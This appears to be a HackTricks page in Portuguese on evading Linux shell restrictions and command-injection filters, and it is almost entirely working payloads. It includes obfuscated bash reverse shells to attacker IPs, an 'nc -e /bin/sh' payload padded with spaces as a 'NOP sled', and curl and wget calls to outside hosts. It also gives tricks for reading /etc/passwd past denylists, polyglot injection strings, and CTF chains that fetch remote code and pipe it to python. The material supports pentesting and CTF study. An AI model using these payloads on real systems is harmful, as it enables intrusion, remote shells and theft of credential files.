# Contornar Restrições do Linux

{{#include ../../../banners/hacktricks-training.md}}

## Bypasses de Limitações Comuns

As coleções de command-injection e evasão de WAF em PayloadsAllTheThings, o cheat sheet de Bo0oM e os dois artigos vinculados do Secjuice fornecem contexto para as variações de sintaxe do shell nesta seção.<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[4]](#references)</sup>

Para identificar um shell sink e confirmar a execução às cegas, consulte [Command Injection](../../../pentesting-web/command-injection.md).

### Reverse Shell

```bash
# Double-Base64 payload
echo "echo $(echo 'bash -i >& /dev/tcp/10.10.14.8/4444 0>&1' | base64 | base64)|ba''se''6''4 -''d|ba''se''64 -''d|b''a''s''h" | sed 's/ /${IFS}/g'
# echo${IFS}WW1GemFDQXRhU0ErSmlBdlpHVjJMM1JqY0M4eE1DNHhNQzR4TkM0NEx6UTBORFFnTUQ0bU1Rbz0K|ba''se''6''4${IFS}-''d|ba''se''64${IFS}-''d|b''a''s''h
```

### Short Rev shell

```bash
#Trick from Dikline
#Get a rev shell with
(sh)0>/dev/tcp/10.10.10.10/443
#Then get the out of the rev shell executing inside of it:
exec >&0
```

### Bypass de caminhos e palavras proibidas

```bash
# Question mark binary substitution
/usr/bin/p?ng # /usr/bin/ping
nma? -p 80 localhost # /usr/bin/nmap -p 80 localhost

# Wildcard(*) binary substitution
/usr/bin/who*mi # /usr/bin/whoami

# Wildcard + local directory arguments
touch -- -la # -- stops processing options after the --
ls *
echo * #List current files and folders with echo and wildcard

# [chars]
/usr/bin/n[c] # /usr/bin/nc

# Quotes
'p'i'n'g # ping
"w"h"o"a"m"i # whoami
ech''o test # echo test
ech""o test # echo test
bas''e64 # base64

#Backslashes
\u\n\a\m\e \-\a # uname -a
/\b\i\n/////s\h

# $@
who$@ami #whoami

# Transformations (case, reverse, base64)
$(tr "[A-Z]" "[a-z]"<<<"WhOaMi") #whoami -> Upper case to lower case
$(a="WhOaMi";printf %s "${a,,}") #whoami -> transformation (only bash)
$(rev<<<'imaohw') #whoami
bash<<<$(base64 -d<<<Y2F0IC9ldGMvcGFzc3dkIHwgZ3JlcCAzMw==) #base64

# Execution through $0
echo whoami|$0

# Uninitialized variables: A uninitialized variable equals to null (nothing)
cat$u /etc$u/passwd$u # Use the uninitialized variable without {} before any symbol
p${u}i${u}n${u}g # Equals to ping, use {} to put the uninitialized variables between valid characters

# New lines
p\
i\
n\
g # These 4 lines will equal to ping

# Fake commands
p$(u)i$(u)n$(u)g # Equals to ping but 3 errors trying to execute "u" are shown
w`u`h`u`o`u`a`u`m`u`i # Equals to whoami but 5 errors trying to execute "u" are shown

# Concatenation of strings using history
!-1 # This will be substitute by the last command executed, and !-2 by the penultimate command
mi # This will throw an error
whoa # This will throw an error
!-1!-2 # This will execute whoami
```

### Contornar espaços proibidos

```bash
# {form}
{cat,lol.txt} # cat lol.txt
{echo,test} # echo test

# IFS - Internal field separator, change " " for any other character ("]" in this case)
cat${IFS}/etc/passwd # cat /etc/passwd
cat$IFS/etc/passwd # cat /etc/passwd

# Put the command line in a variable and then execute it
IFS=];b=wget]10.10.14.21:53/lol]-P]/tmp;$b
IFS=];b=cat]/etc/passwd;$b # Using 2 ";"
IFS=,;`cat<<<cat,/etc/passwd` # Using cat twice
#  Other way, just change each space for ${IFS}
echo${IFS}test

# Using hex format
X=$'cat\x20/etc/passwd'&&$X

# Using tabs
echo "ls\x09-l" | bash

# Undefined variables and !
$u $u # This will be saved in the history and can be used as a space, please notice that the $u variable is undefined
uname!-1\-a # This equals to uname -a
```

### Bypass de barra invertida e barra

```bash
cat ${HOME:0:1}etc${HOME:0:1}passwd
cat $(echo . | tr '!-0' '"-1')etc$(echo . | tr '!-0' '"-1')passwd
```

### Bypass de pipes

```bash
bash<<<$(base64 -d<<<Y2F0IC9ldGMvcGFzc3dkIHwgZ3JlcCAzMw==)
```

### Bypass com codificação hexadecimal

```bash
echo -e "\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64"
cat `echo -e "\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64"`
abc=$'\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64';cat "$abc"
`echo $'cat\x20\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64'`
cat `xxd -r -p <<< 2f6574632f706173737764`
xxd -r -ps <(echo 2f6574632f706173737764)
cat `xxd -r -ps <(echo 2f6574632f706173737764)`
```

### Nomes de comandos sem letras usando aspas octais

As aspas ANSI-C `$'...'` do Bash decodificam escapes octais ao construir uma palavra de comando.<sup>[[7]](#references)</sup>

Uma denylist de letras pode, portanto, falhar se ainda permitir `$`, aspas simples, barras invertidas, dígitos e um separador de comandos. Isso não contorna entradas passadas como um argumento de dados corretamente entre aspas.<sup>[[13]](#references)</sup>

Neste teste local, `:` representa o comando anterior, e `\151\144` é decodificado como `id`.<sup>[[7]](#references)</sup> Os argumentos podem ser codificados como palavras separadas quando há um separador de palavras disponível.<sup>[[13]](#references)</sup>

```bash
:;$'\151\144'
```

### Bypass IPs

```bash
# Decimal IPs
127.0.0.1 == 2130706433
```

### Exfiltração de dados baseada em tempo

```bash
time if [ $(whoami|cut -c 1) == s ]; then sleep 5; fi
```

### Obtendo caracteres de variáveis de ambiente

```bash
echo ${LS_COLORS:10:1} #;
echo ${PATH:0:1} #/
```

### Exfiltração de dados DNS

Para callbacks out-of-band, um serviço no estilo Collaborator, como o Burp Collaborator, pode induzir uma aplicação-alvo a interagir com um servidor externo; o link existente [**pingb**](http://pingb.in) é mantido como navegação histórica, não como uma afirmação de disponibilidade atual.<sup>[[6]](#references)</sup>

### Builtins

Em um shell restrito, os builtins disponíveis são a superfície de comandos restante para estes exemplos; o Bash documenta seus comandos builtin e a gramática de execução.<sup>[[7]](#references)</sup> Ideia de [**devploit**](https://twitter.com/devploit).\
Comece pela navegação existente de [**shell builtins**](https://www.gnu.org/software/bash/manual/html_node/Shell-Builtin-Commands.html) e, em seguida, experimente as seguintes técnicas específicas do Bash:<sup>[[7]](#references)</sup>

```bash
# Get list of builtins
declare builtins

# In these cases PATH won't be set, so you can try to set it
PATH="/bin" /bin/ls
export PATH="/bin"
declare PATH="/bin"
SHELL=/bin/bash

# Hex
$(echo -e "\x2f\x62\x69\x6e\x2f\x6c\x73")
$(echo -e "\x2f\x62\x69\x6e\x2f\x6c\x73")

# Input
read aaa; exec $aaa #Read more commands to execute and execute them
read aaa; eval $aaa

# Get "/" char using printf and env vars
printf %.1s "$PWD"
## Execute /bin/ls
$(printf %.1s "$PWD")bin$(printf %.1s "$PWD")ls
## To get several letters you can use a combination of printf and
declare
declare functions
declare historywords

# Read flag in current dir
source f*
flag.txt:1: command not found: CTF{asdasdasd}

# Read file with read
while read -r line; do echo $line; done < /etc/passwd

# Get env variables
declare

# Get history
history
declare history
declare historywords

# Disable special builtins chars so you can abuse them as scripts
[ #[: ']' expected
## Disable "[" as builtin and enable it as script
enable -n [
echo -e '#!/bin/bash\necho "hello!"' > /tmp/[
chmod +x [
export PATH=/tmp:$PATH
if [ "a" ]; then echo 1; fi # Will print hello!
```

### Polyglot command injection

```bash
1;sleep${IFS}9;#${IFS}';sleep${IFS}9;#${IFS}";sleep${IFS}9;#${IFS}
/*$(sleep 5)`sleep 5``*/-sleep(5)-'/*$(sleep 5)`sleep 5` #*/-sleep(5)||'"||sleep(5)||"/*`*/
```

### Regexes com potencial de bypass

```bash
# A regex that only allow letters and numbers might be vulnerable to new line characters
1%0a`curl http://attacker.com`
```

### Bashfuscator

A invocação a seguir usa o Bashfuscator, um framework de código aberto para ofuscação de Bash; o link do repositório no comentário do código é mantido para navegação.<sup>[[8]](#references)</sup>

```bash
# From https://github.com/Bashfuscator/Bashfuscator
./bashfuscator -c 'cat /etc/passwd'
```

### RCE com 5 caracteres

Os dois exemplos históricos de 5 caracteres a seguir foram mantidos como reproduções de desafios: o repositório principal do desafio está disponível no [repositório de Orange Tsai](https://github.com/orangetw/My-CTF-Web-Challenges), enquanto o segundo link de write-up no bloco de código é apenas para navegação; sua disponibilidade atual não foi verificada.<sup>[[9]](#references)</sup>

```bash
# From the Orange Tsai BabyFirst Revenge challenge: https://github.com/orangetw/My-CTF-Web-Challenges#babyfirst-revenge
#Orange Tsai solution
## Step 1: generate `ls -t>g` to file "_" to be able to execute ls ordening names by cration date
http://host/?cmd=>ls\
http://host/?cmd=ls>_
http://host/?cmd=>\ \
http://host/?cmd=>-t\
http://host/?cmd=>\>g
http://host/?cmd=ls>>_

## Step2: generate `curl orange.tw|python` to file "g"
## by creating the necesary filenames and writting that content to file "g" executing the previous generated file
http://host/?cmd=>on
http://host/?cmd=>th\
http://host/?cmd=>py\
http://host/?cmd=>\|\
http://host/?cmd=>tw\
http://host/?cmd=>e.\
http://host/?cmd=>ng\
http://host/?cmd=>ra\
http://host/?cmd=>o\
http://host/?cmd=>\ \
http://host/?cmd=>rl\
http://host/?cmd=>cu\
http://host/?cmd=sh _
# Note that a "\" char is added at the end of each filename because "ls" will add a new line between filenames whenwritting to the file

## Finally execute the file "g"
http://host/?cmd=sh g


# Another solution from https://infosec.rm-it.de/2017/11/06/hitcon-2017-ctf-babyfirst-revenge/
# Instead of writing scripts to a file, create an alphabetically ordered the command and execute it with "*"
https://infosec.rm-it.de/2017/11/06/hitcon-2017-ctf-babyfirst-revenge/
## Execute tar command over a folder
http://52.199.204.34/?cmd=>tar
http://52.199.204.34/?cmd=>zcf
http://52.199.204.34/?cmd=>zzz
http://52.199.204.34/?cmd=*%20/h*

# Another curiosity if you can read files of the current folder
ln /f*
## If there is a file /flag.txt that will create a hard link
## to it in the current folder
```

### RCE com 4 caracteres

```bash
# In a similar fashion to the previous bypass this one just need 4 chars to execute commands
# it will follow the same principle of creating the command `ls -t>g` in a file
# and then generate the full command in filenames
# generate "g> ht- sl" to file "v"
'>dir'
'>sl'
'>g\>'
'>ht-'
'*>v'

# reverse file "v" to file "x", content "ls -th >g"
'>rev'
'*v>x'

# generate "curl orange.tw|python;"
'>\;\\'
'>on\\'
'>th\\'
'>py\\'
'>\|\\'
'>tw\\'
'>e.\\'
'>ng\\'
'>ra\\'
'>o\\'
'>\ \\'
'>rl\\'
'>cu\\'

# got shell
'sh x'
'sh g'
```

## Bypass de Read-Only/Noexec/Distroless

Se você estiver em um filesystem com **proteções read-only e noexec** ou em uma **imagem distroless**, o ambiente impõe restrições de execução documentadas por Linux `mount(8)` e pelo projeto Distroless; a página vinculada reúne técnicas para contorná-las.<sup>[[11]](#references)[[12]](#references)</sup>

{{#ref}}
bypass-fs-protections-read-only-no-exec-distroless/
{{#endref}}

## Bypass de Chroot e outros Jails

{{#ref}}
../../main-system-information/escaping-from-limited-bash.md
{{#endref}}

## NOP Sled do Bash baseado em espaços ("Bashsledding")

Quando uma vulnerabilidade permite controlar parcialmente um argumento que, em última instância, chega a `system()` ou a outro shell, o offset do payload pode ser incerto. Alan Cao e Will Tan descrevem um caso em um dispositivo embarcado com restrições, no qual um payload de shell foi distribuído pela NVRAM mapeada na memória e prefixado com espaços.<sup>[[5]](#references)</sup>

Portanto, você pode criar um *NOP sled para Bash* prefixando seu comando real com uma longa sequência de espaços ou caracteres de tabulação; o Bash define espaços e tabulações como caracteres em branco que separam palavras em um comando simples.<sup>[[5]](#references)[[7]](#references)</sup>

```bash
# Payload sprayed into an environment variable / NVRAM entry
"                nc -e /bin/sh 10.0.0.1 4444"
# 16× spaces ───┘ ↑ real command
```

Se uma ROP chain (ou outra primitiva de memory corruption) passar um ponteiro para uma string de comando que comece em qualquer posição dentro do bloco de espaços, o Bash poderá interpretar os espaços iniciais restantes até chegar ao comando; no exploit de roteador citado, isso permitiu usar offsets de string incertos.<sup>[[5]](#references)[[7]](#references)</sup>

Casos de uso práticos em alvos embarcados com restrições incluem:<sup>[[5]](#references)</sup>

1. **Blobs de configuração mapeados na memória** (por exemplo, NVRAM) que podem ser acessados entre processos.<sup>[[5]](#references)</sup>
2. Canais de payload nos quais o atacante não pode gravar bytes NULL para alinhar o payload (uma adaptação geral do problema de alinhamento).<sup>[[5]](#references)</sup>
3. Dispositivos embarcados com um ambiente pequeno de BusyBox `ash`/`sh`, que a documentação do BusyBox descreve como applets para sistemas com recursos limitados.<sup>[[10]](#references)</sup>

> 🛠️  Combine essa técnica com gadgets ROP que chamam `system()` em um laboratório controlado; a pesquisa de roteadores citada demonstra essa combinação em hardware com restrições.<sup>[[5]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [PayloadsAllTheThings - Injeção de comandos](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection#exploits)
- [2] [Bo0oM - Folha de dicas para contornar WAF](https://github.com/Bo0oM/WAF-bypass-Cheat-Sheet)
- [3] [Técnicas de evasão de Web Application Firewall (WAF) #2 - theMiddle](https://medium.com/secjuice/web-application-firewall-waf-evasion-techniques-2-125995f3e7b0)
- [4] [Técnicas de evasão de Web Application Firewall (WAF) #3 - theMiddle](https://www.secjuice.com/web-application-firewall-waf-evasion/)
- [5] [Alan Cao e Will Tan — Explorando zero days em hardware abandonado – blog da Trail of Bits](https://blog.trailofbits.com/2025/07/25/exploiting-zero-days-in-abandoned-hardware/)
- [6] [Burp Collaborator - PortSwigger](https://portswigger.net/burp/documentation/desktop/tools/collaborator)
- [7] [bash(1) — página de manual do Linux](https://man7.org/linux/man-pages/man1/bash.1.html)
- [8] [Bashfuscator](https://github.com/Bashfuscator/Bashfuscator)
- [9] [My-CTF-Web-Challenges — Orange Tsai](https://github.com/orangetw/My-CTF-Web-Challenges)
- [10] [BusyBox](https://busybox.net/downloads/BusyBox.html)
- [11] [mount(8) — página de manual do Linux](https://man7.org/linux/man-pages/man8/mount.8.html)
- [12] [Distroless](https://github.com/GoogleContainerTools/distroless)
- [13] [Dojo CTF #36: Shell Escape writeup — YesWeHack](https://www.yeswehack.com/dojo/dojo-ctf-challenge-winners-36)
{{#include ../../../banners/hacktricks-training.md}}
